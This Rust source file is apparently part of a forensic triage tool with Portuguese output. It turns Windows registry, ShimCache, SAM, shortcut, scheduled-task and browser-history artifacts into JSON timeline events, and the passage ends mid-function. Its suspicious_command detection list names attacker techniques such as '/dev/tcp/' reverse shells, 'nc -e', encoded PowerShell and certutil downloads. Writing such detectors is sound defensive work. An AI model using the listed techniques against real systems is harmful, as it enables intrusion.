//! Artifacts turned into events for the Análise: registry, Recycle Bin, shortcuts,
//! scheduled tasks, browser history, shell histories and Linux login records.
//! Every finding becomes one JSON line (`@timestamp`, `message`, `event.*`, fields).

use super::registry::{Hive, Key};
use super::util::{filetime_iso, rot13, u16le, u32le, u64le, unix_iso, utf16, utf16z};
use serde_json::{json, Map, Value};

#[derive(Debug, Clone)]
pub struct Finding {
    pub time: Option<String>,
    pub category: &'static str,
    pub action: &'static str,
    pub message: String,
    pub fields: Map<String, Value>,
    pub suspicious: Option<String>,
}

impl Finding {
    pub fn new(time: Option<String>, category: &'static str, action: &'static str, message: impl Into<String>) -> Self {
        Finding { time, category, action, message: message.into(), fields: Map::new(), suspicious: None }
    }
    pub fn with(mut self, key: &str, value: impl Into<Value>) -> Self {
        let v: Value = value.into();
        if !(v.is_null() || v.as_str() == Some("")) {
            self.fields.insert(key.into(), v);
        }
        self
    }
    pub fn flag(mut self, reason: Option<String>) -> Self {
        if reason.is_some() {
            self.suspicious = reason;
        }
        self
    }
    pub fn to_json(&self, source: &str) -> Value {
        let mut m = Map::new();
        if let Some(t) = &self.time {
            m.insert("@timestamp".into(), json!(t));
        }
        m.insert("message".into(), json!(self.message));
        m.insert("event.category".into(), json!(self.category));
        m.insert("event.action".into(), json!(self.action));
        m.insert("artifact.source".into(), json!(source));
        if let Some(s) = &self.suspicious {
            m.insert("artifact.suspicious".into(), json!(s));
        }
        for (k, v) in &self.fields {
            m.insert(k.clone(), v.clone());
        }
        Value::Object(m)
    }
}

/// Command lines and paths that attackers favour.
pub fn suspicious_command(text: &str) -> Option<String> {
    let l = text.to_ascii_lowercase();
    let rules: [(&str, &str); 22] = [
        ("powershell", "PowerShell"),
        ("-enc", "comando codificado"),
        ("frombase64string", "decodificação Base64"),
        ("iex", "execução de texto (IEX)"),
        ("downloadstring", "download e execução"),
        ("invoke-webrequest", "download"),
        ("bitsadmin", "BITS"),
        ("certutil", "certutil"),
        ("mshta", "mshta"),
        ("rundll32", "rundll32"),
        ("regsvr32", "regsvr32"),
        ("wscript", "wscript"),
        ("cscript", "cscript"),
        ("\\appdata\\", "pasta de usuário (AppData)"),
        ("\\temp\\", "pasta temporária"),
        ("\\users\\public\\", "pasta pública"),
        ("\\programdata\\", "ProgramData"),
        ("cmd.exe /c", "cmd /c"),
        ("http://", "endereço HTTP"),
        ("https://", "endereço HTTPS"),
        ("/dev/tcp/", "shell reverso"),
        ("nc -e", "netcat"),
    ];
    let hits: Vec<&str> = rules.iter().filter(|(k, _)| if *k == "iex" { l.split(|c: char| !c.is_alphanumeric()).any(|w| w == "iex") } else { l.contains(k) }).map(|(_, v)| *v).collect();
    (!hits.is_empty()).then(|| hits.join(", "))
}

fn written(k: &Key) -> Option<String> {
    filetime_iso(k.last_written())
}

pub enum HiveKind {
    System,
    Software,
    Sam,
    User(String),
    UsrClass,
    Amcache,
    Other,
}

pub fn hive_kind(path: &str) -> HiveKind {
    let parts: Vec<&str> = path.split(['\\', '/']).collect();
    let name = parts.last().copied().unwrap_or("").to_ascii_uppercase();
    let user = || parts.iter().position(|p| p.eq_ignore_ascii_case("Users")).and_then(|i| parts.get(i + 1)).map(|s| s.to_string()).unwrap_or_default();
    match name.as_str() {
        "SYSTEM" => HiveKind::System,
        "SOFTWARE" => HiveKind::Software,
        "SAM" => HiveKind::Sam,
        "NTUSER.DAT" => HiveKind::User(user()),
        "USRCLASS.DAT" => HiveKind::UsrClass,
        "AMCACHE.HVE" => HiveKind::Amcache,
        _ => HiveKind::Other,
    }
}

/// Everything worth reporting from one hive.
pub fn registry(hive: &Hive, kind: &HiveKind, out: &mut Vec<Finding>) {
    match kind {
        HiveKind::System => system(hive, out),
        HiveKind::Software => software(hive, out),
        HiveKind::Sam => sam(hive, out),
        HiveKind::User(u) => user(hive, u, out),
        HiveKind::Amcache => amcache(hive, out),
        _ => {}
    }
    for (name, t, values, parent) in hive.deleted_keys() {
        let values = values.join("; ");
        let lower = parent.to_ascii_lowercase();
        let autostart = ["\\run", "\\runonce", "\\services", "\\winlogon", "\\image file execution options"].iter().any(|k| lower.contains(k));
        let reason = suspicious_command(&values).or_else(|| autostart.then(|| "chave de inicialização apagada".to_string()));
        out.push(Finding::new(filetime_iso(t), "registry", "deleted-key", format!("Chave do registro apagada ainda presente na colmeia: {parent}\\{name}{}", if values.is_empty() { String::new() } else { format!(" ({values})") })).with("registry.key", name).with("registry.parent", parent).with("registry.values", values).flag(reason));
    }
}

fn control_set(hive: &Hive) -> String {
    let n = hive.key("Select").and_then(|k| k.dword("Current")).unwrap_or(1);
    format!("ControlSet{n:03}")
}

fn system(hive: &Hive, out: &mut Vec<Finding>) {
    let cs = control_set(hive);
    let k = |p: &str| hive.key(&format!("{cs}\\{p}"));
    if let Some(name) = k("Control\\ComputerName\\ComputerName").and_then(|k| k.string("ComputerName")) {
        out.push(Finding::new(None, "host", "computer-name", format!("Nome do computador: {name}")).with("host.name", name));
    }
    if let Some(tz) = k("Control\\TimeZoneInformation") {
        let name = tz.string("TimeZoneKeyName").unwrap_or_default();
        let bias = tz.dword("ActiveTimeBias").map(|b| b as i32);
        out.push(Finding::new(None, "host", "time-zone", format!("Fuso horário: {name}{}", bias.map(|b| format!(" (UTC{:+})", -b as f64 / 60.0)).unwrap_or_default())).with("host.timezone", name).with("host.timezone_bias_minutes", bias.map(|b| -b)));
    }
    if let Some(v) = k("Control\\Windows").and_then(|k| k.value("ShutdownTime")) {
        if v.data.len() >= 8 {
            out.push(Finding::new(filetime_iso(u64le(&v.data, 0)), "host", "shutdown", "Último desligamento registrado"));
        }
    }
    if let Some(ts) = k("Control\\Terminal Server") {
        if ts.dword("fDenyTSConnections") == Some(0) {
            out.push(Finding::new(written(&ts), "configuration", "rdp-enabled", "Área de Trabalho Remota (RDP) habilitada").flag(Some("acesso remoto habilitado".into())));
        }
    }
    if let Some(services) = k("Services") {
        for s in services.subkeys() {
            let Some(image) = s.string("ImagePath") else { continue };
            let start = s.dword("Start").unwrap_or(9);
            let ty = s.dword("Type").unwrap_or(0);
            let start_label = ["inicialização", "sistema", "automático", "manual", "desabilitado"].get(start as usize).copied().unwrap_or("?");
            let name = s.name();
            let suspicious = suspicious_command(&image).filter(|_| !image.to_ascii_lowercase().contains("\\windows\\system32\\svchost.exe"));
            let driver = ty & 0x3 != 0;
            if driver && suspicious.is_none() {
                continue;
            }
            out.push(
                Finding::new(written(&s), "persistence", "service", format!("{} {name}: {image}", if driver { "Driver" } else { "Serviço" }))
                    .with("service.name", name)
                    .with("service.display_name", s.string("DisplayName").unwrap_or_default())
                    .with("service.start", start_label)
                    .with("service.account", s.string("ObjectName").unwrap_or_default())
                    .with("process.command_line", image)
                    .flag(suspicious),
            );
        }
    }
    if let Some(usb) = k("Enum\\USBSTOR") {
        for class in usb.subkeys() {
            for dev in class.subkeys() {
                let friendly = dev.string("FriendlyName").unwrap_or_else(|| class.name());
                let serial = dev.name();
                let props = dev.path_from("Properties\\{83da6326-97a6-4088-9453-a1923f573b29}");
                // The FILETIME sits on the key itself or on its single subkey, depending on the build.
                let prop = |id: &str| {
                    let k = props.and_then(|p| p.subkey(id))?;
                    let own = k.values().into_iter().find(|v| v.data.len() == 8);
                    let v = own.or_else(|| k.subkeys().into_iter().find_map(|c| c.values().into_iter().find(|v| v.data.len() == 8)))?;
                    filetime_iso(u64le(&v.data, 0))
                };
                let first = prop("0064");
                let mut f = Finding::new(first.clone().or_else(|| written(&dev)), "device", "usb", format!("Dispositivo USB de armazenamento: {friendly}")).with("device.name", friendly.clone()).with("device.serial", serial.clone()).with("device.class", class.name());
                if let Some(t) = &first {
                    f = f.with("device.first_install", t.clone());
                }
                if let Some(t) = prop("0066") {
                    f = f.with("device.last_arrival", t);
                }
                if let Some(t) = prop("0067") {
                    f = f.with("device.last_removal", t);
                }
                out.push(f);
            }
        }
    }
    if let Some(ifaces) = k("Services\\Tcpip\\Parameters\\Interfaces") {
        for i in ifaces.subkeys() {
            let ip = i.string("DhcpIPAddress").or_else(|| i.string("IPAddress"));
            let Some(ip) = ip.filter(|ip| ip != "0.0.0.0") else { continue };
            let lease = i.dword("LeaseObtainedTime").and_then(|t| unix_iso(t as i64));
            out.push(Finding::new(lease.or_else(|| written(&i)), "network", "interface", format!("Interface de rede {}: {ip}", i.name())).with("host.ip", ip).with("network.dhcp_server", i.string("DhcpServer").unwrap_or_default()).with("network.domain", i.string("DhcpDomain").or_else(|| i.string("Domain")).unwrap_or_default()).with("network.gateway", i.string("DhcpDefaultGateway").unwrap_or_default()));
        }
    }
    if let Some(v) = k("Control\\Session Manager\\AppCompatCache").and_then(|k| k.value("AppCompatCache")) {
        for (i, (path, t)) in shimcache(&v.data).into_iter().enumerate() {
            out.push(Finding::new(filetime_iso(t), "execution", "shimcache", format!("ShimCache (presença no sistema; data = modificação do arquivo): {path}")).with("file.path", path.clone()).with("shimcache.position", i as u64).flag(suspicious_command(&path)));
        }
    }
    for bam in [k("Services\\bam\\State\\UserSettings"), k("Services\\bam\\UserSettings")].into_iter().flatten() {
        for sid in bam.subkeys() {
            for v in sid.values() {
                if v.data.len() >= 8 && v.name.contains('\\') {
                    out.push(Finding::new(filetime_iso(u64le(&v.data, 0)), "execution", "bam", format!("Última execução (BAM): {}", v.name)).with("process.executable", v.name.clone()).with("user.id", sid.name()).flag(suspicious_command(&v.name)));
                }
            }
        }
    }
}

/// AppCompatCache entries (path, last modified) for Windows 7 x64, 8.x and 10/11.
pub fn shimcache(d: &[u8]) -> Vec<(String, u64)> {
    let mut out = Vec::new();
    if d.len() < 8 {
        return out;
    }
    if u32le(d, 0) == 0xBADC_0FEE {
        let count = u32le(d, 4) as usize;
        for i in 0..count.min(1024) {
            let e = 0x80 + i * 48;
            let (len, at) = (u16le(d, e) as usize, u64le(d, e + 8) as usize);
            if let Some(p) = d.get(at..at + len) {
                out.push((utf16(p), u64le(d, e + 16)));
            }
        }
        return out;
    }
    let mut p = [0x34usize, 0x30, 0x80].into_iter().find(|&h| d.get(h..h + 4).map(|s| s == b"10ts" || s == b"00ts").unwrap_or(false)).unwrap_or(0);
    if p == 0 {
        return out;
    }
    let win8 = p == 0x80;
    while p + 14 <= d.len() && (&d[p..p + 4] == b"10ts" || &d[p..p + 4] == b"00ts") && out.len() < 4096 {
        let size = u32le(d, p + 8) as usize;
        let len = u16le(d, p + 12) as usize;
        let path = d.get(p + 14..p + 14 + len).map(utf16).unwrap_or_default();
        let t_at = p + 14 + len + if win8 { 8 } else { 0 };
        out.push((path, u64le(d, t_at)));
        p += 12 + size;
    }
    out
}

fn software(hive: &Hive, out: &mut Vec<Finding>) {
    if let Some(v) = hive.key("Microsoft\\Windows NT\\CurrentVersion") {
        let product = v.string("ProductName").unwrap_or_default();
        let build = v.string("CurrentBuild").or_else(|| v.string("CurrentBuildNumber")).unwrap_or_default();
        let display = v.string("DisplayVersion").or_else(|| v.string("ReleaseId")).unwrap_or_default();
        let install = v.value("InstallTime").filter(|x| x.data.len() >= 8).and_then(|x| filetime_iso(u64le(&x.data, 0))).or_else(|| v.dword("InstallDate").and_then(|d| unix_iso(d as i64)));
        // Windows 11 still reports "Windows 10" in ProductName; the build tells them apart.
        let product = if product.contains("Windows 10") && build.parse::<u32>().map(|b| b >= 22000).unwrap_or(false) { product.replace("Windows 10", "Windows 11") } else { product };
        out.push(Finding::new(install, "host", "os", format!("Sistema: {product} {display} (build {build}{}) · instalado", v.dword("UBR").map(|u| format!(".{u}")).unwrap_or_default())).with("host.os.name", product).with("host.os.version", display).with("host.os.build", build).with("host.owner", v.string("RegisteredOwner").unwrap_or_default()).with("host.organization", v.string("RegisteredOrganization").unwrap_or_default()));
    }
    for path in ["Microsoft\\Windows\\CurrentVersion\\Run", "Microsoft\\Windows\\CurrentVersion\\RunOnce", "Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run", "Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\Run", "Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce"] {
        autoruns(hive.key(path), &format!("HKLM\\SOFTWARE\\{path}"), None, out);
    }
    if let Some(w) = hive.key("Microsoft\\Windows NT\\CurrentVersion\\Winlogon") {
        for (name, normal) in [("Shell", "explorer.exe"), ("Userinit", "userinit.exe")] {
            if let Some(v) = w.string(name) {
                let unusual = !v.to_ascii_lowercase().trim_end_matches(',').trim().ends_with(normal);
                out.push(Finding::new(written(&w), "persistence", "winlogon", format!("Winlogon {name}: {v}")).with("registry.value", name).with("process.command_line", v.clone()).flag(unusual.then(|| format!("{name} diferente do padrão ({normal})"))));
            }
        }
        if w.value("DefaultPassword").is_some() {
            out.push(Finding::new(written(&w), "credential", "autologon", format!("Logon automático com senha gravada no registro (usuário {})", w.string("DefaultUserName").unwrap_or_default())).flag(Some("senha em texto no registro".into())));
        }
    }
    if let Some(ifeo) = hive.key("Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options") {
        for e in ifeo.subkeys() {
            if let Some(d) = e.string("Debugger") {
                out.push(Finding::new(written(&e), "persistence", "ifeo", format!("Depurador forçado para {}: {d}", e.name())).with("process.name", e.name()).with("process.command_line", d).flag(Some("Image File Execution Options".into())));
            }
        }
    }
    if let Some(pl) = hive.key("Microsoft\\Windows NT\\CurrentVersion\\ProfileList") {
        for p in pl.subkeys() {
            if let Some(path) = p.string("ProfileImagePath") {
                out.push(Finding::new(written(&p), "user", "profile", format!("Perfil {}: {path}", p.name())).with("user.id", p.name()).with("user.home", path.clone()).with("user.name", path.rsplit('\\').next().unwrap_or("").to_string()));
            }
        }
    }
    if let Some(np) = hive.key("Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Profiles") {
        for p in np.subkeys() {
            let name = p.string("ProfileName").unwrap_or_default();
            let created = p.value("DateCreated").and_then(|v| systemtime(&v.data));
            let last = p.value("DateLastConnected").and_then(|v| systemtime(&v.data));
            let kind = match p.dword("NameType") {
                Some(6) => "cabeada",
                Some(23) => "VPN",
                Some(71) => "sem fio",
                Some(243) => "banda larga móvel",
                _ => "rede",
            };
            out.push(Finding::new(last.clone().or(created.clone()), "network", "profile", format!("Rede {kind} “{name}” (última conexão, hora local)")).with("network.name", name).with("network.type", kind).with("network.first_connected_local", created.unwrap_or_default()));
        }
    }
    for root in ["Microsoft\\Windows\\CurrentVersion\\Uninstall", "Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall"] {
        let Some(u) = hive.key(root) else { continue };
        for app in u.subkeys() {
            let Some(name) = app.string("DisplayName") else { continue };
            let date = app.string("InstallDate").filter(|d| d.len() == 8).map(|d| format!("{}-{}-{}T00:00:00", &d[..4], &d[4..6], &d[6..8]));
            out.push(Finding::new(date.or_else(|| written(&app)), "software", "installed", format!("Programa instalado: {name} {}", app.string("DisplayVersion").unwrap_or_default())).with("package.name", name).with("package.version", app.string("DisplayVersion").unwrap_or_default()).with("package.vendor", app.string("Publisher").unwrap_or_default()).with("package.path", app.string("InstallLocation").unwrap_or_default()));
        }
    }
    if let Some(ex) = hive.key("Microsoft\\Windows Defender\\Exclusions") {
        for kind in ex.subkeys() {
            for v in kind.values() {
                out.push(Finding::new(written(&kind), "defense", "defender-exclusion", format!("Exclusão do Microsoft Defender ({}): {}", kind.name(), v.name)).with("defender.exclusion", v.name.clone()).with("defender.exclusion_type", kind.name()).flag(Some("exclusão no antivírus".into())));
            }
        }
    }
    for (path, value) in [("Microsoft\\Windows Defender\\Real-Time Protection", "DisableRealtimeMonitoring"), ("Policies\\Microsoft\\Windows Defender", "DisableAntiSpyware"), ("Policies\\Microsoft\\Windows Defender\\Real-Time Protection", "DisableRealtimeMonitoring")] {
        if let Some(k) = hive.key(path) {
            if k.dword(value) == Some(1) {
                out.push(Finding::new(written(&k), "defense", "defender-disabled", format!("Microsoft Defender desativado ({value})")).flag(Some("proteção desativada".into())));
            }
        }
    }
}

/// SYSTEMTIME (local time) as text.
fn systemtime(d: &[u8]) -> Option<String> {
    if d.len() < 16 {
        return None;
    }
    let (y, m, day, h, mi, s) = (u16le(d, 0), u16le(d, 2), u16le(d, 6), u16le(d, 8), u16le(d, 10), u16le(d, 12));
    (y > 1990 && (1..=12).contains(&m)).then(|| format!("{y:04}-{m:02}-{day:02}T{h:02}:{mi:02}:{s:02}"))
}

fn autoruns(key: Option<Key>, label: &str, user: Option<&str>, out: &mut Vec<Finding>) {
    let Some(k) = key else { return };
    for v in k.values() {
        let cmd = v.text();
        out.push(Finding::new(written(&k), "persistence", "autorun", format!("Inicialização automática {}: {} = {cmd}", label, v.name)).with("registry.key", label).with("registry.value", v.name.clone()).with("process.command_line", cmd.clone()).with("user.name", user.unwrap_or("")).flag(suspicious_command(&cmd)));
    }
}

fn sam(hive: &Hive, out: &mut Vec<Finding>) {
    let Some(users) = hive.key("SAM\\Domains\\Account\\Users") else { return };
    let mut names = std::collections::HashMap::new();
    if let Some(n) = users.subkey("Names") {
        for u in n.subkeys() {
            let rid = u.values().first().map(|v| v.kind).unwrap_or(0);
            names.insert(rid, (u.name(), u.last_written()));
        }
    }
    for k in users.subkeys() {
        let Ok(rid) = u32::from_str_radix(&k.name(), 16) else { continue };
        let Some(f) = k.value("F").map(|v| v.data).filter(|d| d.len() >= 68) else { continue };
        let (name, created) = names.get(&rid).cloned().unwrap_or((format!("RID {rid}"), 0));
        let acb = u16le(&f, 56);
        let disabled = acb & 1 != 0;
        let logons = u16le(&f, 66);
        out.push(
            Finding::new(filetime_iso(created), "user", "account", format!("Conta local {name} (RID {rid}){}: {logons} logons", if disabled { " · desabilitada" } else { "" }))
                .with("user.name", name.clone())
                .with("user.id", rid as u64)
                .with("user.last_logon", filetime_iso(u64le(&f, 8)).unwrap_or_default())
                .with("user.password_last_set", filetime_iso(u64le(&f, 24)).unwrap_or_default())
                .with("user.last_failed_logon", filetime_iso(u64le(&f, 40)).unwrap_or_default())
                .with("user.logon_count", logons as u64)
                .with("user.failed_count", u16le(&f, 64) as u64)
                .with("user.disabled", disabled),
        );
        if let Some(t) = filetime_iso(u64le(&f, 8)) {
            out.push(Finding::new(Some(t), "authentication", "last-logon", format!("Último logon da conta local {name}")).with("user.name", name.clone()));
        }
    }
    if let Some(admins) = hive.key("SAM\\Domains\\Builtin\\Aliases\\00000220").and_then(|k| k.value("C")).map(|v| v.data) {
        let (off, count) = (u32le(&admins, 0x28) as usize + 0x34, u32le(&admins, 0x30) as usize);
        let mut p = off;
        for _ in 0..count.min(256) {
            let Some(sid) = admins.get(p..) else { break };
            if sid.len() < 8 {
                break;
            }
            let subs = sid[1] as usize;
            let text = format!("S-{}-{}{}", sid[0], u64::from_be_bytes([0, 0, sid[2], sid[3], sid[4], sid[5], sid[6], sid[7]]), (0..subs).map(|i| format!("-{}", u32le(sid, 8 + i * 4))).collect::<String>());
            let rid = if subs > 0 { u32le(sid, 8 + (subs - 1) * 4) } else { 0 };
            let who = names.get(&rid).filter(|_| text.starts_with("S-1-5-21-")).map(|(n, _)| n.clone()).unwrap_or_default();
            out.push(Finding::new(None, "user", "admin-member", format!("Membro do grupo Administradores: {}{text}", if who.is_empty() { String::new() } else { format!("{who} · ") })).with("user.id", text).with("user.name", who).with("group.name", "Administradores"));
            p += 8 + subs * 4;
        }
    }
}

fn user(hive: &Hive, user: &str, out: &mut Vec<Finding>) {
    for path in ["Software\\Microsoft\\Windows\\CurrentVersion\\Run", "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"] {
        autoruns(hive.key(path), &format!("HKCU\\{path}"), Some(user), out);
    }
    if let Some(ua) = hive.key("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist") {
        for g in ua.subkeys() {
            let Some(count) = g.subkey("Count") else { continue };
            for v in count.values() {
                if v.data.len() < 68 {
                    continue;
                }
                let name = rot13(&v.name);
                if name.starts_with("UEME_") {
                    continue;
                }
                let runs = u32le(&v.data, 4);
                out.push(Finding::new(filetime_iso(u64le(&v.data, 60)), "execution", "userassist", format!("Programa aberto pela interface (UserAssist), {runs} vez(es): {name}")).with("process.executable", name.clone()).with("process.run_count", runs as u64).with("user.name", user).flag(suspicious_command(&name)));
            }
        }
    }
    if let Some(mru) = hive.key("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU") {
        let order = mru.string("MRUList").unwrap_or_default();
        for (i, c) in order.chars().enumerate() {
            if let Some(cmd) = mru.string(&c.to_string()) {
                let cmd = cmd.trim_end_matches("\\1").to_string();
                out.push(Finding::new(if i == 0 { written(&mru) } else { None }, "execution", "runmru", format!("Digitado em Executar (Win+R), posição {}: {cmd}", i + 1)).with("process.command_line", cmd.clone()).with("user.name", user).flag(suspicious_command(&cmd)));
            }
        }
    }
    if let Some(tp) = hive.key("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths") {
        for v in tp.values() {
            out.push(Finding::new(written(&tp), "file", "typed-path", format!("Caminho digitado no Explorer: {}", v.text())).with("file.path", v.text()).with("user.name", user));
        }
    }
    if let Some(rdp) = hive.key("Software\\Microsoft\\Terminal Server Client\\Servers") {
        for s in rdp.subkeys() {
            out.push(Finding::new(written(&s), "network", "rdp-outbound", format!("Conexão RDP de saída para {}", s.name())).with("destination.address", s.name()).with("user.target", s.string("UsernameHint").unwrap_or_default()).with("user.name", user));
        }
    }
    if let Some(putty) = hive.key("Software\\SimonTatham\\PuTTY\\Sessions") {
        for s in putty.subkeys() {
            out.push(Finding::new(written(&s), "network", "ssh-session", format!("Sessão PuTTY “{}”: {}", s.name(), s.string("HostName").unwrap_or_default())).with("destination.address", s.string("HostName").unwrap_or_default()).with("user.target", s.string("UserName").unwrap_or_default()).with("user.name", user));
        }
    }
    if let Some(net) = hive.key("Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings") {
        if net.dword("ProxyEnable") == Some(1) {
            out.push(Finding::new(written(&net), "configuration", "proxy", format!("Proxy configurado: {}", net.string("ProxyServer").unwrap_or_default())).with("user.name", user));
        }
    }
    let _ = utf16z;
}

fn amcache(hive: &Hive, out: &mut Vec<Finding>) {
    let Some(files) = hive.key("Root\\InventoryApplicationFile") else { return };
    for f in files.subkeys() {
        let Some(path) = f.string("LowerCaseLongPath") else { continue };
        let sha1 = f.string("FileId").map(|s| s.trim_start_matches("0000").to_string()).unwrap_or_default();
        out.push(Finding::new(written(&f), "execution", "amcache", format!("Programa registrado no Amcache: {path}")).with("file.path", path.clone()).with("file.hash.sha1", sha1).with("file.size", f.string("Size").unwrap_or_default()).with("file.link_date", f.string("LinkDate").unwrap_or_default()).with("package.vendor", f.string("Publisher").unwrap_or_default()).flag(suspicious_command(&path)));
    }
}

// ------------------------------------------------------------------ files

/// Recycle Bin `$I` file: (original path, size, deleted at).
pub fn recycle(d: &[u8]) -> Option<(String, u64, Option<String>)> {
    if d.len() < 28 {
        return None;
    }
    let path = match u64le(d, 0) {
        1 => utf16z(d.get(24..24 + 520)?),
        2 => {
            let n = u32le(d, 24) as usize;
            utf16z(d.get(28..28 + n * 2)?)
        }
        _ => return None,
    };
    Some((path, u64le(d, 8), filetime_iso(u64le(d, 16))))
}

/// Shell link: target times, local path, arguments and the machine that created it.
pub fn lnk(d: &[u8]) -> Option<Finding> {
    if d.len() < 76 || u32le(d, 0) != 0x4C {
        return None;
    }
    let flags = u32le(d, 20);
    let mut p = 76usize;
    if flags & 0x1 != 0 {
        p += 2 + u16le(d, p) as usize;
    }
    let mut target = String::new();
    let mut volume_serial = None;
    if flags & 0x2 != 0 {
        let li = d.get(p..)?;
        let size = u32le(li, 0) as usize;
        let header = u32le(li, 4) as usize;
        let lflags = u32le(li, 8);
        if lflags & 1 != 0 {
            let vol = u32le(li, 12) as usize;
            volume_serial = Some(format!("{:08X}", u32le(li, vol + 8)));
            let base = u32le(li, 16) as usize;
            target = super::util::asciiz(li.get(base..size.min(li.len()))?);
            if header >= 0x24 {
                let ub = u32le(li, 28) as usize;
                if ub > 0 {
                    target = utf16z(li.get(ub..size.min(li.len()))?);
                }
            }
        } else if lflags & 2 != 0 {
            let net = u32le(li, 20) as usize;
            let share = u32le(li, net + 8) as usize;
            target = super::util::asciiz(li.get(net + share..size.min(li.len()))?);
        }
        p += size;
    }
    let unicode = flags & 0x80 != 0;
    let mut strings = Vec::new();
    for bit in [0x4, 0x8, 0x10, 0x20, 0x40] {
        if flags & bit != 0 {
            let n = u16le(d, p) as usize;
            let bytes = if unicode { n * 2 } else { n };
            let s = d.get(p + 2..p + 2 + bytes).map(|b| if unicode { utf16(b) } else { String::from_utf8_lossy(b).into_owned() }).unwrap_or_default();
            strings.push((bit, s));
            p += 2 + bytes;
        }
    }
    let get = |bit: u32| strings.iter().find(|(b, _)| *b == bit).map(|(_, s)| s.clone()).unwrap_or_default();
    let mut machine = String::new();
    for _ in 0..32 {
        let size = u32le(d, p) as usize;
        if size < 4 || p + size > d.len() {
            break;
        }
        if u32le(d, p + 4) == 0xA000_0003 && size >= 0x60 {
            machine = super::util::asciiz(&d[p + 16..p + 32]);
        }
        p += size;
    }
    if target.is_empty() {
        target = get(0x8);
    }
    let args = get(0x20);
    Some(
        Finding::new(filetime_iso(u64le(d, 44)), "file", "shortcut", format!("Atalho para {target}{}", if args.is_empty() { String::new() } else { format!(" {args}") }))
            .with("file.target_path", target.clone())
            .with("file.target_created", filetime_iso(u64le(d, 28)).unwrap_or_default())
            .with("file.target_accessed", filetime_iso(u64le(d, 36)).unwrap_or_default())
            .with("file.target_size", u32le(d, 52) as u64)
            .with("process.args", args.clone())
            .with("file.working_directory", get(0x10))
            .with("host.origin", machine)
            .with("file.volume_serial", volume_serial.unwrap_or_default())
            .flag(suspicious_command(&format!("{target} {args}"))),
    )
}

/// Scheduled task XML (Windows\System32\Tasks).
pub fn task_xml(name: &str, d: &[u8]) -> Option<Finding> {
    let text = if d.starts_with(&[0xff, 0xfe]) { utf16(&d[2..]) } else { String::from_utf8_lossy(d.strip_prefix(b"\xef\xbb\xbf").unwrap_or(d)).into_owned() };
    let text = text.replacen("encoding=\"UTF-16\"", "", 1);
    let doc = roxmltree::Document::parse(&text).ok()?;
    let find = |tag: &str| doc.descendants().find(|n| n.has_tag_name(tag)).and_then(|n| n.text()).map(|s| s.trim().to_string()).unwrap_or_default();
    let commands: Vec<String> = doc.descendants().filter(|n| n.has_tag_name("Exec")).map(|e| {
        let c = e.children().find(|n| n.has_tag_name("Command")).and_then(|n| n.text()).unwrap_or("");
        let a = e.children().find(|n| n.has_tag_name("Arguments")).and_then(|n| n.text()).unwrap_or("");
        format!("{c} {a}").trim().to_string()
    }).collect();
    let triggers: Vec<String> = doc.descendants().find(|n| n.has_tag_name("Triggers")).map(|t| t.children().filter(|n| n.is_element()).map(|n| n.tag_name().name().to_string()).collect()).unwrap_or_default();
    let date = find("Date");
    let date = (!date.is_empty()).then_some(date);
    let cmd = commands.join(" ; ");
    let enabled = find("Enabled");
    Some(
        Finding::new(date, "persistence", "scheduled-task", format!("Tarefa agendada {name}: {}", if cmd.is_empty() { "(ação COM)".to_string() } else { cmd.clone() }))
            .with("task.name", name)
            .with("task.author", find("Author"))
            .with("task.user", find("UserId"))
            .with("task.run_level", find("RunLevel"))
            .with("task.triggers", triggers.join(", "))
            .with("task.enabled", if enabled.is_empty() { "true".to_string() } else { enabled })
            .with("task.hidden", find("Hidden"))
            .with("process.command_line", cmd.clone())
            .flag(suspicious_command(&cmd)),
    )
}

/// Browser history copied to `db` (Chrome/Edge `History`, Firefox `places.sqlite`).
pub fn browser(db: &std::path::Path, browser: &str, user: &str, out: &mut Vec<Finding>) -> Result<(), String> {
    // `db` is a temporary copy (with its -wal beside it), so SQLite may replay the log.
    let conn = rusqlite::Connection::open(db).map_err(|e| e.to_string())?;
    let chrome = |t: i64| if t > 0 { super::util::unix_ms_iso(t / 1000 - 11_644_473_600_000) } else { None };
    if browser == "Firefox" {
        let mut st = conn.prepare("SELECT p.url, COALESCE(p.title,''), v.visit_date FROM moz_historyvisits v JOIN moz_places p ON v.place_id = p.id ORDER BY v.visit_date LIMIT 500000").map_err(|e| e.to_string())?;
        let rows = st.query_map([], |r| Ok((r.get::<_, String>(0)?, r.get::<_, String>(1)?, r.get::<_, i64>(2)?))).map_err(|e| e.to_string())?;
        for (url, title, t) in rows.flatten() {
            out.push(Finding::new(super::util::unix_ms_iso(t / 1000), "web", "visit", format!("{browser}: {url}")).with("url.full", url).with("web.title", title).with("user.name", user).with("browser.name", browser));
        }
        return Ok(());
    }
    if let Ok(mut st) = conn.prepare("SELECT u.url, COALESCE(u.title,''), v.visit_time FROM visits v JOIN urls u ON v.url = u.id ORDER BY v.visit_time LIMIT 500000") {
        if let Ok(rows) = st.query_map([], |r| Ok((r.get::<_, String>(0)?, r.get::<_, String>(1)?, r.get::<_, i64>(2)?))) {
            for (url, title, t) in rows.flatten() {
                out.push(Finding::new(chrome(t), "web", "visit", format!("{browser}: {url}")).with("url.full", url).with("web.title", title).with("user.name", user).with("browser.name", browser));
            }
        }
    }
    if let Ok(mut st) = conn.prepare("SELECT COALESCE(target_path,''), COALESCE(tab_url,''), start_time, COALESCE(total_bytes,0) FROM downloads ORDER BY start_time LIMIT 100000") {
        if let Ok(rows) = st.query_map([], |r| Ok((r.get::<_, String>(0)?, r.get::<_, String>(1)?, r.get::<_, i64>(2)?, r.get::<_, i64>(3)?))) {
            for (path, url, t, size) in rows.flatten() {
